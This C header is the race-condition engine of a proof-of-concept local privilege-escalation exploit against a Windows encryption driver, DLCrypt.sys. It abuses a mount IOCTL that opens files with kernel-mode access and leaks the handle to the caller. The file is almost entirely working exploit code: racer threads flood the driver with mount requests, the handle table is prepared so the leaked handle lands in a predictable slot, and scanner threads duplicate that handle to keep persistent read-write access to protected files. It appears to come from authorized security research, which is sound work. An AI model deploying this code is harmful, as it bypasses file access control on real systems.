/*
 * dlcrypt_race.h - shared handle-leak race engine for the DLCrypt.sys LPE PoC.
 *
 * Vulnerability (see ../driver-security-report.md, CRITICAL finding):
 *   IOCTL 0x72000 on \\.\DLCrypt (METHOD_BUFFERED, FILE_ANY_ACCESS, default
 *   device DACL). With run-in-process=1 and PID=0 the mount worker runs as a
 *   PsCreateSystemThread INSIDE the caller's process; that worker calls
 *   ZwCreateFile(GENERIC_READ|GENERIC_WRITE|SYNCHRONIZE, OBJ_CASE_INSENSITIVE,
 *   FILE_OPEN, share READ|WRITE) on the caller-named path with neither
 *   OBJ_FORCE_ACCESS_CHECK nor OBJ_KERNEL_HANDLE, PreviousMode=KernelMode.
 *   The handle is placed in the CALLER's handle table and the file DACL is
 *   never evaluated (confused deputy). It stays open while the driver parses
 *   the 64 KiB container header and runs the PBKDF2 KDF, then ZwCloses on
 *   failure. Duplicate the handle inside that window and the object reference
 *   survives the driver's ZwClose -> PERSISTENT RW on any unprotected file.
 *
 * v2 race engineering:
 *   - device opened FILE_FLAG_OVERLAPPED; each racer keeps `depth` mounts
 *     IN FLIGHT -> overlapping leak windows, attempts/sec independent of KDF
 *     latency. Unique volume number per (racer, seq) - no device-name
 *     collisions between racers; drive letters staggered per racer.
 *   - quiesce: redirected (disk-type) std handles are moved out of the handle
 *     table for the race duration and restored afterwards.
 *   - slot prediction: filler handles wedge the table up to a known point,
 *     then a 24-slot window is freed; the leaked handle (lowest-free
 *     allocation) lands there with high probability.
 *   - duplicate-first, identify-later: the expensive NtQueryObject path
 *     resolution runs on the DUPLICATE, after the object reference is already
 *     secured; empty slots cost a single failing NtDuplicateObject.
 *   - optional handle-table diff (NtQuerySystemInformation class 16, layout
 *     self-validated at runtime, auto-disabled when it does not match).
 *   - scanners partition the table, spin the predicted window first, run
 *     pinned to the top core; racers use the remaining cores; the process
 *     runs HIGH_PRIORITY_CLASS during the race.
 *   - NTSTATUS histogram + KDF-window latency stats for diagnosis.
 *
 * Lab-only. Do not run outside an authorized lab VM.
 */
#ifndef DLCRYPT_RACE_H
#define DLCRYPT_RACE_H

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define FIELD_SIZE_ARRAY(a) (sizeof(a) / sizeof((a)[0]))

#define IOCTL_MOUNT         0x00072000
#define IOCTL_DISMOUNT      0x0007200c   /* in: >=0x10; +4 letter, +8 vol no, +0xc force */
#define MOUNT_REQ_SIZE      0x2dc

/* mount request field offsets (evidence/key-functions.md) */
#define MNT_STATUS          0x000   /* out NTSTATUS                                     */
#define MNT_PATH            0x004   /* WCHAR[0x104]; driver prepends "\??\"              */
#define MNT_PASS            0x20c   /* WCHAR[0x24]; junk - header/KDF path must fail     */
#define MNT_LETTER          0x258   /* DWORD <= 25                                       */
#define MNT_VOLNO           0x25c   /* DWORD: \Device\DLCryptVolume_%d_%c uniqueness     */
#define MNT_SECTORSZ        0x260
#define MNT_RO              0x26c   /* 0 -> worker requests GENERIC_WRITE                */
#define MNT_GLOBAL          0x270
#define MNT_EXCL            0x274   /* 0 -> share READ|WRITE                             */
#define MNT_RUNPROC         0x27c   /* !=0 -> worker thread inside a user process        */
#define MNT_PID             0x2d0   /* ULONGLONG; 0 -> caller's own process              */
#define MNT_GMODE           0x2d8

/* every failed mount attempt also rewrites bytes 0x209..0x216 of the target
 * (HIGH finding) - restore targets from a backup, as dlcrypt_lpe does.        */

#define RACE_MAX_DEPTH    16
#define RACE_SCAN_MAX     0x20000
#define RACE_PRED_SLOTS   24
#define RACE_WEDGE_COUNT  512
#define NT_SUCCESS_(s)    ((LONG)(s) >= 0)

typedef struct {
    HANDLE        dev;
    WCHAR         driver_path[520];      /* path handed to the driver              */
    WCHAR         cmp_nt[520];           /* target NT path to match on captures    */
    volatile LONG stop;
    volatile LONG captured;
    volatile HANDLE h_won;
    volatile LONG rounds_done;           /* completed mounts (all racers)          */
    int           racers, scanners, rounds_per_racer, depth;
    int           predict, quiesce, async_dev;
    DWORD         letter_idx;            /* base free letter; racers stagger it    */
    HANDLE        pred[RACE_PRED_SLOTS]; /* freed (predicted) handle values         */
    int           npred;
    HANDLE        filler[RACE_WEDGE_COUNT];
    int           nfiller;
    BYTE          pre[RACE_SCAN_MAX / 4];/* handle slot existed at race start       */
    LONG          hist[8];               /* driver status histogram                 */
    volatile LONG64 lat_min, lat_max, lat_sum, lat_n;   /* issue->complete, us     */
    HANDLE        std_keep[3];           /* quiesce: saved std handles             */
    HANDLE        nul_dev;
    PVOID         diff_buf;              /* SystemHandleInformation snapshot       */
    ULONG         diff_len;
    int           diff_ok;
} RACE;

typedef struct {
    int           racers, scanners, rounds, depth;
    int           no_predict, no_quiesce, no_diff;
    const WCHAR  *nt_override;
} RACE_OPTS;

/* ------------------------------------------------------------- diagnosis --- */

static const char __attribute__((unused)) *ntstatus_str(ULONG st)
{
    switch (st) {
    case 0x00000000: return "SUCCESS";
    case 0xC000000D: return "INVALID_PARAMETER";
    case 0xC0000022: return "ACCESS_DENIED (minifilter?)";
    case 0xC0000033: return "OBJECT_NAME_INVALID";
    case 0xC0000034: return "OBJECT_NAME_NOT_FOUND (bad path)";
    case 0xC0000039: return "OBJECT_PATH_INVALID";
    case 0xC000003A: return "NO_SUCH_DEVICE";
    case 0xC0000043: return "SHARING_VIOLATION (file locked)";
    case 0xC00000BB: return "NOT_SUPPORTED";
    default:         return "unknown";
    }
}

static int hist_bucket(ULONG st)
{
    switch (st) {
    case 0x00000000: return 0;                    /* mount HELD: handle never closed! */
    case 0xC0000043: return 1;
    case 0xC0000034: return 2;
    case 0xC000000D: case 0xC0000033: case 0xC0000039: return 3;
    case 0xC0000022: return 4;
    case 0xC000003A: return 5;
    default:         return 6;
    }
}

static const char *hist_name(int b)
{
    static const char *n[8] = { "SUCCESS", "SHARING", "NOT_FOUND", "BAD_PARAM",
                                "DENIED", "NO_DEV", "OTHER", "x" };
    return n[b];
}

static LARGE_INTEGER g_qpc_freq;

static LONG64 qpc_us_now(void)
{
    LARGE_INTEGER c;
    QueryPerformanceCounter(&c);
    return (LONG64)((c.QuadPart * 1000000) / (c.QuadPart ? g_qpc_freq.QuadPart : 1));
}

static void race_lat_update(RACE *rc, LONG64 us)
{
    if (rc->lat_min == 0 || us < rc->lat_min)
        InterlockedExchange64(&rc->lat_min, us);
    if (us > rc->lat_max)
        InterlockedExchange64(&rc->lat_max, us);
    InterlockedExchangeAdd64(&rc->lat_sum, us);
    InterlockedIncrement64(&rc->lat_n);
}

/* ------------------------------------------------- ntdll entry points --- */

typedef LONG (WINAPI *PFN_NTQUERYOBJECTNAME)(HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef LONG (WINAPI *PFN_NTDUP)(HANDLE, HANDLE, HANDLE, PHANDLE, ACCESS_MASK, ULONG, ULONG);
typedef LONG (WINAPI *PFN_NTQSI)(ULONG, PVOID, ULONG, PULONG);

static PFN_NTDUP  p_NtDuplicateObject;
static PFN_NTQSI  p_NtQuerySystemInformation;

static void race_api_init(void)
{
    HMODULE ntdll;
    if (g_qpc_freq.QuadPart == 0)
        QueryPerformanceFrequency(&g_qpc_freq);
    if (p_NtDuplicateObject)
        return;
    ntdll = GetModuleHandleW(L"ntdll.dll");
    if (ntdll) {
        p_NtDuplicateObject = (PFN_NTDUP)(void *)
            GetProcAddress(ntdll, "NtDuplicateObject");
        p_NtQuerySystemInformation = (PFN_NTQSI)(void *)
            GetProcAddress(ntdll, "NtQuerySystemInformation");
    }
}

/* Duplicate with the same access; one syscall, no name query. */
static HANDLE race_dup_same(HANDLE src)
{
    HANDLE dup = NULL;
    if (p_NtDuplicateObject) {
        return NT_SUCCESS_(p_NtDuplicateObject(GetCurrentProcess(), src,
                         GetCurrentProcess(), &dup, 0, 0, 0x00000002)) ? dup : NULL;
    }
    return DuplicateHandle(GetCurrentProcess(), src, GetCurrentProcess(), &dup,
                           0, FALSE, DUPLICATE_SAME_ACCESS) ? dup : NULL;
}

/* Expensive checks run HERE, i.e. after the reference is already secured. */
static BOOL dup_is_target(HANDLE dup, const WCHAR *cmp_nt)
{
    WCHAR p[520];
    DWORD n;
    if (GetFileType(dup) != FILE_TYPE_DISK)
        return FALSE;
    n = GetFinalPathNameByHandleW(dup, p, FIELD_SIZE_ARRAY(p), VOLUME_NAME_NT);
    return n != 0 && n < FIELD_SIZE_ARRAY(p) && _wcsicmp(p, cmp_nt) == 0;
}

/* -------------------------------------------------------- device opening --- */

static HANDLE open_dlcrypt_device(int *async_ok)
{
    static const DWORD acc[] = { GENERIC_READ | GENERIC_WRITE, GENERIC_READ, 0 };
    int i;
    for (i = 0; i < 3; i++) {                      /* preferred: overlapped        */
        HANDLE h = CreateFileW(L"\\\\.\\DLCrypt", acc[i], FILE_SHARE_READ | FILE_SHARE_WRITE,
                               NULL, OPEN_EXISTING, FILE_FLAG_OVERLAPPED, NULL);
        if (h != INVALID_HANDLE_VALUE) {
            if (async_ok) *async_ok = 1;
            return h;
        }
    }
    for (i = 0; i < 3; i++) {                      /* fallback: synchronous        */
        HANDLE h = CreateFileW(L"\\\\.\\DLCrypt", acc[i], FILE_SHARE_READ | FILE_SHARE_WRITE,
                               NULL, OPEN_EXISTING, 0, NULL);
        if (h != INVALID_HANDLE_VALUE) {
            if (async_ok) *async_ok = 0;
            return h;
        }
    }
    return INVALID_HANDLE_VALUE;
}

static BOOL resolve_nt_path(const WCHAR *dos, WCHAR *out, ULONG cch)
{
    HANDLE h = CreateFileW(dos, FILE_READ_ATTRIBUTES,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
    DWORD n;
    if (h == INVALID_HANDLE_VALUE)
        return FALSE;
    n = GetFinalPathNameByHandleW(h, out, cch, VOLUME_NAME_NT);
    CloseHandle(h);
    return n != 0 && n < cch;
}

static DWORD pick_free_letter(void)
{
    DWORD mask = GetLogicalDrives(), i;
    for (i = 0; i < 26; i++)
        if (!(mask & (1ul << i)))
            return i;
    return 25;
}

/* ------------------------------------------------------------ quiesce ------ */

static void quiesce_begin(RACE *rc)
{
    static const DWORD idx[] = { STD_INPUT_HANDLE, STD_OUTPUT_HANDLE, STD_ERROR_HANDLE };
    int i;
    if (!rc->quiesce)
        return;
    rc->nul_dev = CreateFileW(L"NUL", GENERIC_READ | GENERIC_WRITE, 0, NULL,
                              OPEN_EXISTING, 0, NULL);
    for (i = 0; i < 3; i++) {
        HANDLE h = GetStdHandle(idx[i]);
        if (h == NULL || h == INVALID_HANDLE_VALUE || GetFileType(h) != FILE_TYPE_DISK)
            continue;
        rc->std_keep[i] = h;                    /* keep the object alive...        */
        SetStdHandle(idx[i],
                     rc->nul_dev != INVALID_HANDLE_VALUE ? rc->nul_dev : NULL);
        CloseHandle(h);                         /* ...remove the value from table  */
    }
}

static void quiesce_end(RACE *rc)
{
    static const DWORD idx[] = { STD_INPUT_HANDLE, STD_OUTPUT_HANDLE, STD_ERROR_HANDLE };
    int i;
    for (i = 0; i < 3; i++)
        if (rc->std_keep[i])
            SetStdHandle(idx[i], rc->std_keep[i]);   /* still valid, new table slot */
    if (rc->nul_dev && rc->nul_dev != INVALID_HANDLE_VALUE)
        CloseHandle(rc->nul_dev);
    rc->nul_dev = NULL;
}

/* ----------------------------------------------------- slot prediction --- */

static void wedge_begin(RACE *rc)
{
    WCHAR self[MAX_PATH * 2];
    int i, free_n;
    if (!rc->predict)
        return;
    if (GetModuleFileNameW(NULL, self, FIELD_SIZE_ARRAY(self)) == 0)
        wcscpy(self, L"C:\\Windows\\System32\\kernel32.dll");
    for (i = 0; i < RACE_WEDGE_COUNT; i++) {
        HANDLE h = CreateFileW(self, FILE_READ_ATTRIBUTES,
                               FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                               NULL, OPEN_EXISTING, 0, NULL);
        if (h == NULL || h == INVALID_HANDLE_VALUE)
            break;
        rc->filler[i] = h;
        rc->nfiller = i + 1;
    }
    /* free the top few filler slots: the next lowest-free allocation lands there */
    free_n = rc->nfiller / 2 > RACE_PRED_SLOTS ? RACE_PRED_SLOTS : rc->nfiller / 2;
    for (i = rc->nfiller - free_n; i < rc->nfiller && rc->npred < RACE_PRED_SLOTS; i++) {
        if (!rc->filler[i])
            continue;
        rc->pred[rc->npred++] = rc->filler[i];  /* remembered value = allocation slot */
        CloseHandle(rc->filler[i]);
        rc->filler[i] = NULL;
    }
    rc->nfiller -= free_n;
}

static void wedge_end(RACE *rc)
{
    int i;
    for (i = 0; i < RACE_WEDGE_COUNT; i++)
        if (rc->filler[i]) {
            CloseHandle(rc->filler[i]);
            rc->filler[i] = NULL;
        }
    rc->nfiller = 0;
    rc->npred = 0;
}

static void race_snapshot(RACE *rc)
{
    DWORD fl;
    ULONG_PTR v;
    memset(rc->pre, 0, sizeof rc->pre);
    for (v = 4; v < RACE_SCAN_MAX; v += 4)
        rc->pre[v / 4] = GetHandleInformation((HANDLE)v, &fl) ? 1 : 0;
}

/* ------------------------------------------- SystemHandleInformation diff --- */

/* class 16 x64 layout per Wine/phnt; self-validated at runtime, so a wrong
 * guess simply disables the stage instead of misbehaving. NOTE: the USHORT
 * Handle field is truncated on x64 - covers our predicted low slots; the
 * partitioned walk covers everything else anyway. */
typedef struct {
    ULONG ProcessId;
    UCHAR ObjectTypeNumber;
    UCHAR Flags;
    USHORT Handle;
    ULONG GrantedAccess;
    ULONG HandleCount;
    PVOID Object;
} RACE_SYS_HANDLE;
typedef struct {
    ULONG NumberOfHandles;
    RACE_SYS_HANDLE Handles[1];
} RACE_SYS_HANDLES;

static BOOL diff_probe(RACE *rc)
{
    ULONG ret = 0, n, i, selfcnt = 0;
    RACE_SYS_HANDLES *hdr;
    rc->diff_len = 1 << 20;
    rc->diff_buf = malloc(rc->diff_len);
    if (!rc->diff_buf || !p_NtQuerySystemInformation)
        return FALSE;
    if (!NT_SUCCESS_(p_NtQuerySystemInformation(16, rc->diff_buf, rc->diff_len, &ret)))
        return FALSE;
    hdr = (RACE_SYS_HANDLES *)rc->diff_buf;
    n = hdr->NumberOfHandles;
    if ((size_t)8 + (size_t)n * sizeof(RACE_SYS_HANDLE) > rc->diff_len)
        return FALSE;                            /* inconsistent: layout guess off */
    for (i = 0; i < n; i++)
        if (hdr->Handles[i].ProcessId == (ULONG)(ULONG_PTR)GetCurrentProcessId())
            selfcnt++;
    if (selfcnt == 0 || selfcnt > 8192)
        return FALSE;                            /* layout mismatch -> no self hits */
    return TRUE;
}

static void diff_pass(RACE *rc);

/* ------------------------------------------------------- capture routine --- */

static void race_try_slot(RACE *rc, ULONG_PTR v)
{
    HANDLE dup;
    if (v < 4 || v >= RACE_SCAN_MAX || rc->pre[v / 4])
        return;
    dup = race_dup_same((HANDLE)v);               /* one syscall; empty slot -> fast fail */
    if (!dup)
        return;
    if (dup_is_target(dup, rc->cmp_nt)) {         /* slow checks run off the window     */
        rc->h_won = dup;
        InterlockedExchange(&rc->captured, 1);
        InterlockedExchange(&rc->stop, 1);
        return;
    }
    CloseHandle(dup);
}

/* ---------------------------------------------------------- scanners ------- */

typedef struct { RACE *rc; int id; } SCANNER_ARG;

static DWORD WINAPI race_scanner(LPVOID arg)
{
    SCANNER_ARG *sa = (SCANNER_ARG *)arg;
    RACE *rc = sa->rc;
    int id = sa->id, tick = 0;
    DWORD_PTR span = (RACE_SCAN_MAX - 4) / (DWORD_PTR)rc->scanners;
    ULONG_PTR lo = 4 + span * (DWORD_PTR)id;
    ULONG_PTR hi = id == rc->scanners - 1 ? RACE_SCAN_MAX : lo + span;
    while (!rc->stop) {
        int i;
        for (i = 0; i < rc->npred && !rc->stop; i++)
            race_try_slot(rc, (ULONG_PTR)(DWORD_PTR)rc->pred[i]);
        if (id == 0 && rc->diff_ok && (tick++ & 3) == 0)
            diff_pass(rc);
        {
            ULONG_PTR v;
            for (v = lo; v < hi && !rc->stop; v += 4)
                race_try_slot(rc, v);
        }
    }
    return 0;
}

static void diff_pass(RACE *rc)
{
    RACE_SYS_HANDLES *hdr = (RACE_SYS_HANDLES *)rc->diff_buf;
    ULONG ret = 0, n, i;
    if (!NT_SUCCESS_(p_NtQuerySystemInformation(16, rc->diff_buf, rc->diff_len, &ret)))
        return;
    n = hdr->NumberOfHandles;
    if ((size_t)8 + (size_t)n * sizeof(RACE_SYS_HANDLE) > rc->diff_len)
        return;
    for (i = 0; i < n && !rc->stop; i++)
        if (hdr->Handles[i].ProcessId == (ULONG)(ULONG_PTR)GetCurrentProcessId())
            race_try_slot(rc, (ULONG_PTR)hdr->Handles[i].Handle);
}

/* ------------------------------------------------------------ racers ------- */

typedef struct { RACE *rc; int id; } RACER_ARG;

static void fill_mount_req(RACE *rc, BYTE *buf, int racer_id, DWORD seq)
{
    memset(buf, 0, MOUNT_REQ_SIZE);
    wcsncpy((WCHAR *)(buf + MNT_PATH), rc->driver_path, 0x103);
    buf[MNT_PATH + 0x206] = 0; buf[MNT_PATH + 0x207] = 0;   /* force NUL */
    ((WCHAR *)(buf + MNT_PASS))[0] = L'x';                   /* junk password */
    *(DWORD *)(buf + MNT_LETTER)  = (rc->letter_idx + racer_id) % 26;
    *(DWORD *)(buf + MNT_VOLNO)   = 0x5000 + racer_id * 0x10000 + (seq & 0xFFFF);
    *(DWORD *)(buf + MNT_RO)      = 0;                       /* want RW      */
    *(DWORD *)(buf + MNT_EXCL)    = 0;                       /* share RW     */
    *(DWORD *)(buf + MNT_RUNPROC) = 1;                       /* in caller... */
    *(ULONGLONG *)(buf + MNT_PID) = 0;                       /* ...process   */
}

static void harvest_status(RACE *rc, BYTE *buf, LONG64 ts_us)
{
    ULONG st = *(ULONG *)buf;
    InterlockedIncrement(&rc->hist[hist_bucket(st)]);
    if (ts_us)
        race_lat_update(rc, qpc_us_now() - ts_us);
    InterlockedIncrement(&rc->rounds_done);
}

static DWORD WINAPI race_racer(LPVOID arg)
{
    RACER_ARG *ra = (RACER_ARG *)arg;
    RACE *rc = ra->rc;
    int id = ra->id;
    int depth = rc->depth > RACE_MAX_DEPTH ? RACE_MAX_DEPTH : rc->depth;
    BYTE *buf[RACE_MAX_DEPTH];
    OVERLAPPED ov[RACE_MAX_DEPTH];
    HANDLE ev[RACE_MAX_DEPTH];
    LONG64 ts[RACE_MAX_DEPTH];
    BOOL pend[RACE_MAX_DEPTH];
    int k, round, drain_to;

    for (k = 0; k < depth; k++) {
        buf[k] = (BYTE *)calloc(1, MOUNT_REQ_SIZE);
        ts[k] = 0; pend[k] = FALSE;
        memset(&ov[k], 0, sizeof ov[k]);
        ev[k] = rc->async_dev
                    ? CreateEventW(NULL, TRUE, FALSE, NULL) : NULL;
        if (!buf[k] || (rc->async_dev && !ev[k]))
            depth = k;                                  /* shrink to what we got */
        if (!buf[k] || (rc->async_dev && !ev[k]))
            break;
    }
    if (depth < 1)
        return 1;

    for (round = 0; round < rc->rounds_per_racer && !rc->stop; round++) {
        for (k = 0; k < depth && !rc->stop; k++) {
            if (pend[k])
                continue;
            fill_mount_req(rc, buf[k], id, (DWORD)round * depth + k);
            if (rc->async_dev) {
                ResetEvent(ev[k]);
                ov[k].hEvent = ev[k];
                if (DeviceIoControl(rc->dev, IOCTL_MOUNT, buf[k], MOUNT_REQ_SIZE,
                                    buf[k], MOUNT_REQ_SIZE, NULL, &ov[k])) {
                    harvest_status(rc, buf[k], 0);      /* completed synchronously */
                } else if (GetLastError() == ERROR_IO_PENDING) {
                    pend[k] = TRUE;
                    ts[k] = qpc_us_now();
                } else {
                    harvest_status(rc, buf[k], 0);
                }
            } else {
                DWORD ret = 0;
                DeviceIoControl(rc->dev, IOCTL_MOUNT, buf[k], MOUNT_REQ_SIZE,
                                buf[k], MOUNT_REQ_SIZE, &ret, NULL);
                harvest_status(rc, buf[k], 0);
            }
        }
        if (!rc->async_dev)
            continue;
        /* harvest completed in-flight mounts */
        {
            DWORD w = WaitForMultipleObjects((DWORD)depth, ev, FALSE, 5);
            if (w != WAIT_TIMEOUT && w != WAIT_FAILED) {
                k = (int)(w - WAIT_OBJECT_0);
                if (k >= 0 && k < depth && pend[k]) {
                    DWORD dummy = 0;
                    GetOverlappedResult(rc->dev, &ov[k], &dummy, FALSE);
                    pend[k] = FALSE;
                    harvest_status(rc, buf[k], ts[k]);
                }
            }
        }
    }

    /* buffers are referenced by pending IRPs until completion - drain them. */
    drain_to = rc->captured ? 10000 : 1000;
    for (k = 0; k < depth; k++) {
        if (!pend[k])
            continue;
        if (rc->async_dev && ev[k])
            WaitForSingleObject(ev[k], drain_to);
        GetOverlappedResult(rc->dev, &ov[k], NULL, FALSE);
        harvest_status(rc, buf[k], ts[k]);
        pend[k] = FALSE;
    }
    for (k = 0; k < depth; k++) {
        if (buf[k])
            free(buf[k]);
        if (ev[k])
            CloseHandle(ev[k]);
    }
    return 0;
}

/* polite cleanup of a failed-mount volume device (evidence/ioctl-inventory.csv:
 * >=0x10, +4 letter, +8 volume number, +0xc force) */
static void __attribute__((unused))
race_dismount_vol(HANDLE dev, DWORD letter_idx, DWORD volno)
{
    BYTE b[0x10] = { 0 };
    DWORD ret = 0;
    *(DWORD *)(b + 4)  = letter_idx;
    *(DWORD *)(b + 8)  = volno;
    *(DWORD *)(b + 12) = 1;                          /* force */
    DeviceIoControl(dev, IOCTL_DISMOUNT, b, sizeof b, b, sizeof b, &ret, NULL);
}

static BOOL handle_is_writable(HANDLE h)
{
    DWORD wr = 0xBADF;
    BOOL ok = WriteFile(h, "", 0, &wr, NULL);
    return ok && wr == 0;
}

/* --------------------------------------------------- affinity helpers --- */

static DWORD_PTR mask_bit(DWORD_PTR aff, int idx)   /* idx-th set bit of aff */
{
    int i, seen = 0;
    for (i = 0; i < 8 * (int)sizeof aff; i++) {
        if (!(aff & ((DWORD_PTR)1 << i)))
            continue;
        if (seen == idx)
            return (DWORD_PTR)1 << i;
        seen++;
    }
    return aff;
}

#endif /* DLCRYPT_RACE_H */
